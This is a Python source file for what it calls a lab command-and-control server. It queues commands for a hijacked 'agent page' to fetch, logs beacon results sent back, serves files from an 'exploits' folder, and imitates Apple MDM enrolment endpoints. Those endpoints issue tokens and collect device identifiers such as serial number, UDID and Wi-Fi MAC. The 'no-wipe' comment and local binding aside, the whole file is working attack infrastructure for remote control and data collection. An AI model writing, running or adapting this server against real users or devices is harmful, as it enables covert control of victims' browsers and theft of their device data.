# C2 server (lab): beacon channel + command queue => full remote control of the agent page.
# Layers: GET /cmd?sid= (pop command) | POST /push {sid,cmd} (enqueue) | POST /beacon (results/heartbeats)
# Constraint honored: nothing destructive is ever sent by default (no-wipe policy).
import http.server, functools, json, os, datetime, threading
from urllib.parse import urlparse, parse_qs

BASE = os.path.dirname(os.path.abspath(__file__))
REP  = os.path.join(BASE, "reports")
CAP  = os.path.join(REP, "beacon_capture.json")
LOG  = os.path.join(REP, "beacon_log.jsonl")
LOCK = threading.Lock()

def load(p, d):
    try:
        with open(p, encoding="utf-8") as f: return json.load(f)
    except Exception: return d

def save(p, d):
    os.makedirs(os.path.dirname(p), exist_ok=True)
    with open(p, "w", encoding="utf-8") as f: json.dump(d, f, ensure_ascii=False, indent=2)

class H(http.server.SimpleHTTPRequestHandler):
    def _json(self, obj, code=200):
        body = json.dumps(obj).encode()
        self.send_response(code)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers(); self.wfile.write(body)

    def do_GET(self):
        u = urlparse(self.path)
        if u.path == "/cmd":
            sid = (parse_qs(u.query).get("sid") or ["default"])[0]
            with LOCK:
                q = load(os.path.join(REP, "c2_queue.json"), {})
                cmds = q.get(sid, [])
                q[sid] = cmds[1:]
                save(os.path.join(REP, "c2_queue.json"), q)
            self._json({"cmd": cmds[0] if cmds else None}); return
        if u.path == "/state":
            self._json(load(os.path.join(REP, "c2_state.json"), {})); return
        if u.path == "/beacon":
            self._json({"ok": True}); return
        if u.path == "/mdm/inventory":
            with LOCK:
                st = load(os.path.join(REP, "c2_state.json"), {})
            self._json(st.get("mdm", {})); return
        super().do_GET()

    def do_POST(self):
        u = urlparse(self.path)
        n = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(n).decode("utf-8", "replace") if n else ""
        if u.path == "/push":
            try: d = json.loads(body or "{}")
            except Exception: d = {}
            sid = d.get("sid", "default"); cmd = d.get("cmd")
            with LOCK:
                q = load(os.path.join(REP, "c2_queue.json"), {})
                q.setdefault(sid, []).append(cmd)
                save(os.path.join(REP, "c2_queue.json"), q)
            self._json({"ok": True, "queued": cmd, "depth": len(q[sid])}); return
        if u.path == "/beacon":
            rec = {"received_at": datetime.datetime.now().isoformat(timespec="seconds"),
                   "bytes": n, "payload": body}
            try: rec["json"] = json.loads(body)
            except Exception: rec["json"] = None
            os.makedirs(REP, exist_ok=True)
            with open(LOG, "a", encoding="utf-8") as f:
                f.write(json.dumps(rec, ensure_ascii=False) + "\n")
            j = rec["json"] or {}
            sid = j.get("sid", "default")
            with LOCK:
                st = load(os.path.join(REP, "c2_state.json"), {})
                st[sid] = {"type": j.get("type"), "at": rec["received_at"], "last": j}
                save(os.path.join(REP, "c2_state.json"), st)
                if j.get("type") not in ("heartbeat",):
                    save(CAP, rec)
            print("[BEACON]", j.get("type"), sid, n, "bytes")
            self._json({"ok": True}); return
        import re as _re, uuid as _uuid
        if u.path == "/mdm/authenticate":
            m = _re.search(r"<key>Topic</key>\s*<string>(.*?)</string>", body)
            tok = _uuid.uuid4().hex[:16]
            with LOCK:
                st = load(os.path.join(REP, "c2_state.json"), {})
                st["mdm"] = {"token": tok, "topic": m.group(1) if m else None,
                             "auth_at": datetime.datetime.now().isoformat(timespec="seconds")}
                save(os.path.join(REP, "c2_state.json"), st)
            plist = ('<?xml version="1.0" encoding="UTF-8"?>'
                     '<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">'
                     '<plist version="1.0"><dict>'
                     '<key>Token</key><string>' + tok + '</string>'
                     '<key>ProtocolVersion</key><string>1</string>'
                     '<key>ProtocolTarget</key><string>3</string>'
                     '</dict></plist>')
            b = plist.encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "application/x-apple-aspen-mdm")
            self.send_header("Content-Length", str(len(b)))
            self.end_headers(); self.wfile.write(b); return
        if u.path.startswith("/mdm/"):
            g = lambda k: (_re.search(r"<key>" + k + r"</key>\s*<string>(.*?)</string>", body) or [None, None])[1]
            info = {k: v for k, v in ((k, g(k)) for k in
                    ("DeviceName", "ProductName", "ProductVersion", "SerialNumber",
                     "WiFiMAC", "BuildVersion", "UDID", "OSVersion",
                     "HostName", "BatteryLevel", "DeviceCapacity", "AvailableCapacity",
                     "CellularTechnology", "MusicUserFamilyId", "DeviceDisplayName")) if v}
            with LOCK:
                st = load(os.path.join(REP, "c2_state.json"), {})
                st.setdefault("mdm", {})
                st["mdm"].update({"inventory": info,
                                  "report_at": datetime.datetime.now().isoformat(timespec="seconds")})
                save(os.path.join(REP, "c2_state.json"), st)
            print("[MDM] report", info)
            self._json({"ok": True, "stored": bool(info)}); return
        self.send_response(404); self.end_headers()

    def log_message(self, *a): pass

if __name__ == "__main__":
    http.server.ThreadingHTTPServer(("127.0.0.1", 8000), functools.partial(H, directory="exploits")).serve_forever()
